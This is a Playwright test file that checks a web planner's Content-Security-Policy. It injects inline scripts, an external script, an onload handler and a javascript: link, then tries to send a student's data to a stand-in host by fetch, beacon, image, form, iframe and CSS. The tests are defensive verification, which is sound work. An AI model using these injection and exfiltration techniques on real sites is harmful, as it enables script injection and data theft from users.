import assert from "node:assert/strict";
import test from "node:test";
import type { Page } from "playwright";
import { openApp, waitUntilLoaded } from "./helpers/browser-app.ts";

// The Content-Security-Policy (lib/server/security-headers.ts) says what the
// page may load, run and talk to. These tests put something else into the built
// page in Chromium, as a hole in LoadLens would, so run `pnpm build` first. That
// the page itself needs no more is what every other browser test shows: what the
// policy stops is one of the errors that they look for.

const ELSEWHERE = "https://elsewhere.example";

/**
 * Notes what the policy stops from the next load on, as "directive address". The
 * result waits for as many entries as a test expects and gives them out in order.
 */
async function noteWhatIsStopped(page: Page) {
  await page.addInitScript(() => {
    const stopped: string[] = [];
    Reflect.set(window, "stopped", stopped);
    document.addEventListener("securitypolicyviolation", ({ blockedURI, effectiveDirective }) => {
      stopped.push(`${effectiveDirective} ${blockedURI}`);
    });
  });
  return async (count: number) => {
    const found = await page.waitForFunction((least) => {
      const stopped = Reflect.get(window, "stopped") as string[];
      return stopped.length >= least && stopped.toSorted();
    }, count);
    return await found.jsonValue() as string[];
  };
}

test("policy: a script that gets into the page does not run, and neither does one of another site", async () => {
  const app = await openApp({ start: "new" });
  try {
    const { page } = app;
    const stopped = await noteWhatIsStopped(page);
    const mark = "document.documentElement.dataset.ran = 'yes'";
    await page.route(`${ELSEWHERE}/**`, (route) => route.fulfill({ contentType: "text/javascript", body: mark }));
    await page.route(new URL("/", page.url()).href, async (route) => {
      const response = await route.fetch();
      const body = (await response.text()).replace("</body>", `
        <script>${mark}</script>
        <script src="${ELSEWHERE}/script.js"></script>
        <img src="/favicon.svg" alt="" onload="${mark}">
        <a href="javascript:${mark}">A link that is a script</a>
        </body>`);
      await route.fulfill({ response, body });
    });
    await page.reload();
    await waitUntilLoaded(page);
    await page.getByText("A link that is a script").click();

    assert.deepEqual(await stopped(4), [
      "script-src-attr inline",
      `script-src-elem ${ELSEWHERE}/script.js`,
      "script-src-elem inline",
      "script-src-elem inline",
    ]);
    assert.equal(await page.locator("html").getAttribute("data-ran"), null);
    // The planner works all the same.
    await page.getByRole("button", { name: "Load demo week" }).click();
    await page.getByText("Interface analysis").first().waitFor();
    assert.equal(app.errors.length, 4, "each of them is an error of the page");
  } finally {
    await app.close();
  }
});

test("policy: the page can send nothing to another site", async () => {
  const app = await openApp({ start: "new" });
  try {
    const { page } = app;
    const stopped = await noteWhatIsStopped(page);
    await page.reload();
    await waitUntilLoaded(page);
    await page.evaluate(async (elsewhere) => {
      const week = "a student's week";
      await fetch(elsewhere, { method: "POST", body: week }).catch(() => {});
      navigator.sendBeacon(elsewhere, week);
      new Image().src = `${elsewhere}/?${week}`;
      const form = document.createElement("form");
      form.action = elsewhere;
      document.body.append(form);
      form.submit();
      const frame = document.createElement("iframe");
      frame.src = elsewhere;
      document.body.append(frame);
      const style = document.createElement("style");
      style.textContent = `body { background: url("${elsewhere}/") }`;
      document.body.append(style);
    }, ELSEWHERE);
    const everything = ["connect-src", "connect-src", "form-action", "frame-src", "img-src", "style-src-elem"];
    assert.deepEqual((await stopped(everything.length)).map((entry) => entry.split(" ")[0]), everything);
  } finally {
    await app.close();
  }
});
